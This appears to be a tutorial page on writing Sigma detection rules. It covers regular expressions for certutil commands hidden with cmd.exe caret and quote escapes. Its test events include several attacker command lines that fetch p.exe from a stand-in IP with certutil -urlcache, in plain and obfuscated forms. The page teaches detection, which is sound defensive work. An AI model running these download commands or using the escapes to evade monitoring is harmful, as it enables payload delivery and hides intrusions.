---
icon: hunt
title: Carets and quotes
description: Match program names that cmd.exe escapes with carets and quotes, using case-insensitive regular expressions.
badges: ["|re", "|re|i"]
attack: ["T1027.010"]
---

> [!TIP] Do this
> 1. Match the escaped name with `re|i`, paired with an exact `Image` condition so the regex runs on few events.
> 2. Turn on script block and process command-line logging, which record the command after the shell has stripped the escapes.

## Carets and quotes

In `cmd.exe` the caret is an escape character, and cmd strips it before running the command, so `c^e^r^t^u^t^i^l` runs `certutil` and breaks every rule that looks for the plain name. Quotes behave the same way, and `"cer"tutil` finds `certutil.exe` too. Because cmd removes both before it starts the child, the escapes only ever appear in the `cmd.exe` process event, so that is the event the rule has to look at.

> [!FIELD] FireEye, 2018
> Daniel Bohannon's [DOSfuscation write-up](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques) observed that attackers add small amounts of obfuscation to payloads that were already detected, to break rigid rules. His Invoke-DOSfuscation framework generates thousands of obfuscated sample commands, which makes it a good source of test events for the rule below.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10-11"
title: Cmd starts certutil
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains: 'certutil'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

The three obfuscated commands slip through, and adding them to the list will not help for long. A caret can go between any two letters, so `certutil` alone has 128 caret patterns before you add quotes. Before reading on, try to replace `contains` with a regular expression that allows any number of carets or quotes between the letters. Use the `re` modifier, and add `|i` for case.

## Regular expressions with `re`

The pattern below reads as the letters of `certutil`, each followed by zero or more carets or quotes. Leave off `|i` and it misses `C^eR"tU"t^iL`, because `re` is the only Sigma match that is case-sensitive by default.

```sigma live targets="splunk,esql,kusto@microsoft_xdr,eql,lucene" focus="10-11"
title: Cmd starts certutil, obfuscated or not
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|re|i: 'c[\^"]*e[\^"]*r[\^"]*t[\^"]*u[\^"]*t[\^"]*i[\^"]*l'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

You'll want to keep the `Image` selection beside the regular expression, so the expensive match only runs on `cmd.exe` events. Switch targets and you'll see how differently each backend applies the pattern. The differences decide how much the rule costs to run.

| Backend | How the pattern is applied | What to watch |
| --- | --- | --- |
| Splunk | A `\| regex` command after the base search | The base search must narrow the events first |
| ES\|QL | `rlike` with `.*(...).*`, and `(?i)` turned into `[cC]` classes | `rlike` must match the whole value |
| Lucene | `/.*(...).*/` on the field | A leading `.*` is one of the slowest Elasticsearch queries |
| EQL | `regex~` | Same leading-wildcard cost as Lucene |
| KQL | `matches regex` with `(?i)` | RE2 has no lookarounds or backreferences |

Whatever your backend, it's best to keep to the regular expression subset the [Sigma specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md) allows: classes, alternation, groups, anchors and quantifiers.

## Layers behind the command line

Matching obfuscated text is a workaround for a log you may not have. With [script block logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) on, PowerShell writes the decoded script to event 4104, and rules such as SigmaHQ's [Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml) match plain text. You should keep the process creation rule too, as many fleets don't enable the logging and an administrator can turn it off.

> [!FIELD] Mandiant, 2016
> Matthew Dunwoody's [Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility) pointed out that script block logging records de-obfuscated code as it runs, including commands passed with `-EncodedCommand` and code hidden with XOR or Base64. It is still the cheapest way to see what an encoded command did.

Beukema's [ArgFuscator](https://github.com/wietze/windows-command-line-obfuscation) also documents shorthand switches such as `/encod`, quotes inside arguments and invisible Unicode characters. No modifier covers them all, so you'll need a behaviour rule for each risky tool as well, one that doesn't care how the command was spelled. For `certutil`, SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml) fires on the connection itself. The [renamed binaries](/docs/deeper/renamed) and [network egress](/docs/deeper/egress) pages cover the other layers.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [PowerShell: about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [Daniel Bohannon: DOSfuscation](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques)
- [SigmaHQ: Potential Dosfuscation Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_dosfuscation.yml)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
